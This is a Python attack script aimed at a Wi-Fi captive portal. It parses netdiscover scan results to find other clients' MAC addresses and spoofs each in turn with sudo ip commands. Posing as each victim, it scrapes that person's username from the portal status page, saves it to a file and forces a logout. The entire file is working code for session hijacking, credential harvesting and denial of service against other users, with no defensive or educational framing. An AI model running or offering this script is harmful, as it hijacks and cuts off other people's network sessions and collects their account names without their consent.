#! /usr/bin/python3
import requests
import subprocess
import re
import sys
import time
import os

from collections import defaultdict


TARGET_DOMAIN = "http://192.168.10.1"
TARGET_URL = f"{TARGET_DOMAIN}/login"
LOGOUT_URL = f"{TARGET_DOMAIN}/logout"
STATUS_URL = f"{TARGET_DOMAIN}/status"

INTERFACE = "wlan0"
OUTPUT_FILE = f"{TARGET_DOMAIN[7:]}.txt"
ATTEMPT = None


def get_live_macs(file_path="netdiscover_result.txt"):
    """Parses a netdiscover output file, filters out duplicate bot/honeypot profiles,

    and returns a clean list of unique, valid MAC addresses.
    """
    mac_to_ips = defaultdict(set)

    try:
        with open(file_path, "r") as f:
            for line in f:
                if (
                    not line.strip()
                    or "MAC Address" in line
                    or "IP Address" in line
                ):
                    continue

                parts = line.split(maxsplit=4)
                if len(parts) >= 2:
                    ip, mac = parts[0], parts[1].lower().strip()
                    mac_to_ips[mac].add(ip)
    except FileNotFoundError:
        print(f"[!] {file_path} not found!")
        return []

    # Return only MACs that are associated with exactly one IP address
    macs = [mac for mac, ips in mac_to_ips.items() if len(ips) == 1]
    return macs

def force_logout(url=LOGOUT_URL, att=ATTEMPT):
    params = {"erase-cookie": "True"}
    response = requests.get(url, params)
    
    if response.status_code == 200:
        print(f"[{att}] Logout Successfully!")
    else:
        print(f"[{att}] Logout Failed, Status Code :{response.status_code}")
        

import subprocess
import os
import time

def wait_for_interface_ready(interface_name=INTERFACE, timeout=5):
    """Polls the system status files to ensure the card is ready."""
    operstate_path = f"/sys/class/net/{interface_name}/operstate"
    start_time = time.time()
    
    while time.time() - start_time < timeout:
        try:
            if os.path.exists(operstate_path):
                with open(operstate_path, 'r') as f:
                    state = f.read().strip()
                # 'up' or 'unknown' means the state change completed in the kernel
                if state in ['up', 'unknown']:
                    return True
        except IOError:
            pass
        time.sleep(0.1)  # Check every 100ms
    return False

def change_mac(interface=INTERFACE, new_mac="a8:6b:ad:35:04:55", att=ATTEMPT):
    """Changes the MAC address of a specified network interface using the modern 'ip' tool.

    Requires root privileges (sudo).
    """
    try:
        print(f"[{att}] Bringing {interface} DOWN...")
        subprocess.run(["sudo", "ip", "link", "set", interface, "down"], check=True)

        print(f"[{att}] Changing MAC address of {interface} to {new_mac}...")
        subprocess.run(
            ["sudo", "ip", "link", "set", interface, "address", new_mac],
            check=True,
        )

        print(f"[{att}] Bringing {interface} BACK UP...")
        subprocess.run(["sudo", "ip", "link", "set", interface, "up"], check=True)

        # Replacing the blind wait with a dynamic hardware verification
        print(f"[{att}] Verifying hardware readiness...")
        if wait_for_interface_ready(interface, timeout=5):
            print(f"[{att}] MAC address successfully changed to {new_mac} and card is ready.")
            return True
        else:
            print(f"[{att}] Warning: Interface is UP administratively, but state is not ready.")
            return False

    except subprocess.CalledProcessError as e:
        print(f"[{att}] Failed to change MAC address: {e}")
        return False



def save_hotspot_username(url=STATUS_URL, output_file=OUTPUT_FILE, att=ATTEMPT):
    """Fetches the captive portal status page, verifies the connection,

    extracts the username, and saves it to a text file.
    """
    try:
        # 1. Fetch the status webpage
        print(f"[{att}] Fetching status...")
        response = requests.get(url, allow_redirects=False, timeout=10)
        
        print(f"[{att}] Status code: {response.status_code}")

        # 2. Verify response status is 200 OK
        if response.status_code == 302:
            print(
                f"[{att}] Unauthenticated User, {response.status_code} redirect to login page."
            )
            return False
            
        if response.status_code != 200:
            print(
                f"[{att}] Server returned unhealthy status code: {response.status_code}"
            )
            return False

        # 3. Match the greeting string: "<h1>Hi, <username>!</h1>"
        match = re.search(r"<h1>Hi,\s*([^!<\s]+)!", response.text)

        if match:
            username = match.group(1)
            print(f"[{att}] Successfully extracted username: {username}")

            # 4. Save username to the requested target file
            with open(output_file, "w") as f:
                f.write(username + "\n")

            print(f"[{att}] Saved to {output_file}")
            return True
        else:
            print(f"[{att}] Found valid page, but could not parse username pattern.")
            print(response.text)
            return False

    except requests.exceptions.RequestException as e:
        print(f"[{att}] Connection Error: Could not connect to {url}. Details: {e}")
        return False


def wait_for_interface_sys(interface_name=INTERFACE, timeout=10):
    operstate_path = f"/sys/class/net/{interface_name}/operstate"
    carrier_path = f"/sys/class/net/{interface_name}/carrier"
    
    start_time = time.time()
    while time.time() - start_time < timeout:
        try:
            if os.path.exists(operstate_path):
                with open(operstate_path, 'r') as f:
                    state = f.read().strip()
                
                # Check if the operational state is up
                if state in ['up', 'unknown']:
                    # Optional: Check if physical carrier link is detected
                    if os.path.exists(carrier_path):
                        with open(carrier_path, 'r') as c:
                            if c.read().strip() == '1':
                                return True
                    else:
                        return True
        except IOError:
            pass  # Files might be locked or temporarily unavailable
            
        time.sleep(0.2)
        
    return False


def kick_all_out():
    macs = get_live_macs()
    targets = macs[:-1]
    print(f"[SETUP] Found {len(targets)} unique clients!")
    
    try:
        for attempt, mac in enumerate(targets, start=1):
            att = f"Attempt - {attempt}"
            
            try:
                change_mac(INTERFACE, mac, att)
                print(f"[{att}] Checking {INTERFACE} status...")
                if wait_for_interface_ready():
                    time.sleep(7)
                    print(f"[{att}] Interface is ready.")
                    if save_hotspot_username(STATUS_URL, OUTPUT_FILE, att):
                        force_logout(LOGOUT_URL, att)
                    
            except Exception as e:
                print(f"[{att}] Fatal Error, skipping {mac}")
                print(f"[{att}] Attention: {e}")
                
            print(f"[{att}] Completed!\n")      
                
    except Exception as e:
        print(f"[{att}] Unexpected error occured: {e}")
        
if __name__ == "__main__":
    try:
        kick_all_out()
    except KeyboardInterrupt:
        print(f"[*] Goodbye!")
